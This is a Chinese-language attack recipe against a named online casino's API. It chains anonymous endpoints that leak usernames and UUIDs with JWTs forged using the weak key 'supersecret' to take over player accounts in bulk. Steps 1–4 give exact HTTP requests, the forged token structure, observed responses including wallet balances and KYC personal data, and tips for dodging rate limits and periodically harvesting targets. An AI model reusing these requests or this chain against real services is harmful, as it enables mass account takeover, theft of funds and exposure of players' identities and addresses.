# 匿名公开接口泄露真实玩家 username→UUID，串接弱 JWT 密钥实现批量账户接管

## 适用面
- 目标模式：赌局/博彩类 API 提供「全球中奖流」公开接口 + 公开玩家主页接口，玩家 JWT 为 HS256 弱密钥（本案 "supersecret"，另有条目证实）。
- 全链路无需注册、登录、OTP、验证码，纯匿名。

## 前置条件
1. 站点暴露 GET /api/v1/games/global-wins 与 GET /api/v1/profile/{username}（均无鉴权）。
2. 若要升级为账户接管：玩家端 JWT 验签密钥为已知弱值（本案 supersecret），且目标账号 tokenVersion=0，或配合 ver 绕过（见关联条目 wulfcasino-player-jwt-tokenversion-ver-bypass-supersecret-takeover）。

## 步骤 1：匿名收割真实玩家 username
```
GET /api/v1/games/global-wins?limit=100 HTTP/2
Host: api.wulfcasino.com
（无 Authorization 头）
```
判据：HTTP 200，JSON 数组，每条含 winAmount/playCurrency 与 user.username。
实测：200，首条 {"id":"18a8e571-...","winAmount":9,"playCurrency":"wulfCash","user":{"avatar":null,"username":"Jessical420"}}；limit=100 一轮拿到 124 个真实 username。

## 步骤 2：匿名 username → userId(UUID)
```
GET /api/v1/profile/Jessical420 HTTP/2
Host: api.wulfcasino.com
（无 Authorization 头）
```
判据：200 {"status":true,"message":"Public profile retrieved successfully","data":{"id":"<UUID>","username":"<username>"}}。
实测：124/124 全部解析成功（如 Jessical420 → ce7b0a2f-4a96-4d2a-b096-a209c0852f10）。

## 步骤 3：弱密钥伪造 {sub} 试接管
header {"alg":"HS256","typ":"JWT"}，payload {"sub":"<UUID>"}，HMAC-SHA256，key="supersecret"。
```
GET /api/v1/auth/me
Host: api.wulfcasino.com
Authorization: Bearer <forged>
```
判据：200 返回该 UUID 的真实账户资料；同令牌 GET /api/v1/wallet/balance 200 返回余额。
实测：{"sub":"08bc80b8-981d-4b74-ab87-59fd44a0c3a9"} → /auth/me 200（User_788377）；/wallet/balance 200 {"wulfCash":0.15,"wulfCoin":720000}。批量结果：首批 18+ 账号 200（另一轮统计约 80+ 可读资料/余额），其余 401 "Session expired. Please sign in again." —— 401 的根因与解法见关联条目（payload 需加 "ver":<tokenVersion>）。

## 步骤 4：PII / KYC 读取
```
GET /api/v1/kyc/me      Authorization: Bearer <forged>
GET /api/v1/profile/me  Authorization: Bearer <forged>
```
实测：接管 aea3089f-beb4-4e3b-9bc1-58a60825edf5（邮箱 <REDACTED>）→ /kyc/me 200 {"status":"APPROVED","reviewAnswer":"GREEN","userId":"aea3089f-..."}（Sumsub 结果：真实姓名/美国住址/DOB），/profile/me 200 返回 fullName/地址/DOB。真实玩家 PII 在本条目一律脱敏，复现时以实测回显为准。

## 失败常见原因
- /auth/me 401 "Session expired. Please sign in again."：该用户 tokenVersion>0，需在 payload 加 "ver"（见关联 auth-bypass 条目），并非链路失效。
- /profile/{username} 404：用户名不存在/已注销 —— 只用 global-wins 返回的活跃名单。
- global-wins 返回空数组或被限速：降低 limit、加延时轮询；该接口只反映近期中奖，名单会滚动，需周期性收割。